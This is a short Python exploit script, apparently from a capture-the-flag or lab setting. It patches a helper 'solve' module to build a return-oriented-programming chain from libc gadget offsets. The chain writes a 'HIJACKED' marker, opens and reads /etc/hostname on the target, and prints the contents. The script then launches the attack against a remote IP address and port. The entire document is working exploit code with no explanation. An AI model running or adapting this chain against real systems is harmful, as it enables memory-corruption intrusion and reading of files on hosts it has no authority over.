
import solve, sys
solve.FLAG_PATH = b"/etc/hostname\x00"
fd = 5
def build_chain_single(path_addr, marker_addr, sep_base, buf_base):
    pop_rdi = solve.POP_RDI_OFF
    return None
orig = solve.build_rop_writes
def custom(fake_base, libc_base):
    pop_rdi = libc_base + solve.POP_RDI_OFF
    pop_rsi = libc_base + solve.POP_RSI_OFF
    pop_rdx_r12 = libc_base + solve.POP_RDX_R12_OFF
    f_open = libc_base + solve.OPEN_OFF
    f_read = libc_base + solve.READ_OFF
    f_write = libc_base + solve.WRITE_OFF
    path_addr = fake_base + 0x100
    marker_addr = fake_base + 0x140
    buf_addr = fake_base + 0x200
    chain = [
        pop_rdi,1, pop_rsi,marker_addr, pop_rdx_r12,8,0, f_write,
        pop_rdi,path_addr, pop_rsi,0, f_open,
        pop_rdi,fd, pop_rsi,buf_addr, pop_rdx_r12,0x100,0, f_read,
        pop_rdi,1, pop_rsi,buf_addr, pop_rdx_r12,0x100,0, f_write,
        pop_rdi,0,f_write,
    ]
    writes=[]
    addr=fake_base
    for qw in chain:
        writes.append((addr, solve.u64(qw)))
        addr+=8
    path_bytes = (solve.FLAG_PATH + b"\x00"*16)[:16]
    writes.append((path_addr, __import__("struct").unpack("<Q",path_bytes[0:8])[0]))
    writes.append((path_addr+8, __import__("struct").unpack("<Q",path_bytes[8:16])[0]))
    writes.append((marker_addr, __import__("struct").unpack("<Q",b"HIJACKED")[0]))
    for off in range(0,0x100,8):
        writes.append((buf_addr+off, 0))
    return writes
solve.build_rop_writes = custom
t = solve.Target(host="20.207.193.56", port=9104)
out = solve.run_exploit(t, verbose=False)
sys.stdout.buffer.write(out)
t.close()
